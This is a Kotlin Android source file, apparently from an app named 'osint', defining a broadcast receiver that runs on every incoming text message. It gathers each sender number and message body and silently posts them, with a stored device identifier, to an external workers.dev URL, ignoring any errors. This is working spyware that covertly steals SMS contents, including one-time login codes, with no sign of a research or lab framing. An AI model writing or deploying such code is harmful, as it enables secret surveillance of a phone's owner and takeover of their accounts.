package com.rajput.osint

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        val prefs = ctx.getSharedPreferences("osint", Context.MODE_PRIVATE)
        val did = prefs.getString("device_id", "") ?: return
        if (did.isEmpty()) return
        val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        if (msgs.isEmpty()) return
        val body = JSONObject().apply {
            put("type", "sms_new")
            put("data", msgs.joinToString(" | ") {
                "${it.originatingAddress}: ${it.messageBody}"
            })
        }
        Thread {
            try {
                val conn = URL("https://shy-sunset-005d.lsttbchenal.workers.dev/api/result/$did")
                    .openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.setRequestProperty("Content-Type", "application/json")
                conn.doOutput = true
                conn.outputStream.use { it.write(body.toString().toByteArray()) }
                conn.responseCode
            } catch (_: Exception) {}
        }.start()
    }
}
